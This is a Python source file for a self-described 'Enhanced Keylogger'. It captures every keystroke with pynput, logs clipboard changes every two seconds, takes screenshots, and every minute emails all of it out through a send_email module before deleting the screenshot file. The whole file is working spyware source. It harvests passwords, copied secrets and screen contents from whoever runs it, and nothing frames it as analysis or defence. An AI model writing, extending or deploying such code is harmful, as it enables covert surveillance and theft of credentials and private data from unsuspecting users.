import pynput
from pynput.keyboard import Key, Listener
import send_email
import threading
import time
import pyperclip
from PIL import ImageGrab
import os
from datetime import datetime

print("Enhanced Keylogger started - Monitoring keystrokes, clipboard, and taking screenshots every 1 minute")

# Global variables
keystrokes = []
clipboard_history = []
last_clipboard_content = ""
keystrokes_lock = threading.Lock()
clipboard_lock = threading.Lock()

def on_press(key):
    """Capture keystrokes"""
    global keystrokes
    k = str(key).replace("'", "")
    
    if k == "Key.space":
        k = " "
    elif k == "Key.enter":
        k = "\n"
    elif k == "Key.tab":
        k = "\t"
    elif k == "Key.backspace":
        k = "[BACKSPACE]"
    elif k.startswith("Key."):
        k = f"[{k.replace('Key.', '').upper()}]"
    
    with keystrokes_lock:
        keystrokes.append(k)

def on_release(key):
    """Handle key release events"""
    if key == Key.esc:
        print("Escape pressed - stopping keylogger")
        return False

def monitor_clipboard():
    """Monitor clipboard for copy/paste activity"""
    global last_clipboard_content, clipboard_history
    
    while True:
        try:
            current_clipboard = pyperclip.paste()
            if current_clipboard != last_clipboard_content and current_clipboard.strip():
                timestamp = datetime.now().strftime("%H:%M:%S")
                with clipboard_lock:
                    clipboard_history.append(f"[{timestamp}] {current_clipboard}")
                last_clipboard_content = current_clipboard
                print(f"Clipboard updated: {current_clipboard[:50]}...")
        except Exception as e:
            print(f"Clipboard monitoring error: {e}")
        
        time.sleep(2)  # Check clipboard every 2 seconds

def take_screenshot():
    """Take a screenshot and save it"""
    try:
        screenshot = ImageGrab.grab()
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"screenshot_{timestamp}.png"
        screenshot.save(filename)
        print(f"Screenshot saved: {filename}")
        return filename
    except Exception as e:
        print(f"Screenshot error: {e}")
        return None

def send_report():
    """Send email report with keystrokes, clipboard activity, and screenshot every 1 minute"""
    global keystrokes, clipboard_history
    
    while True:
        time.sleep(60)  # Wait 1 minute
        
        # Gather keystroke data
        with keystrokes_lock:
            keystroke_message = ''.join(keystrokes) if keystrokes else "No keystrokes captured in the last minute"
            keystrokes = []  # Clear after capturing
        
        # Gather clipboard data
        with clipboard_lock:
            clipboard_message = '\n'.join(clipboard_history) if clipboard_history else "No clipboard activity in the last minute"
            clipboard_history = []  # Clear after capturing
        
        # Take screenshot
        screenshot_path = take_screenshot()
        
        # Send email with all information
        try:
            send_email.sendEmailWithAttachment(keystroke_message, clipboard_message, screenshot_path)
            print("Report sent successfully!")
            
            # Clean up screenshot file after sending
            if screenshot_path and os.path.exists(screenshot_path):
                os.remove(screenshot_path)
                print(f"Cleaned up {screenshot_path}")
                
        except Exception as e:
            print(f"Error sending report: {e}")

# Start clipboard monitoring thread
clipboard_thread = threading.Thread(target=monitor_clipboard, daemon=True)
clipboard_thread.start()

# Start email reporting thread
email_thread = threading.Thread(target=send_report, daemon=True)
email_thread.start()

# Start keystroke listener
print("Starting keystroke monitoring... Press ESC to stop.")
with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()

print("Keylogger stopped.")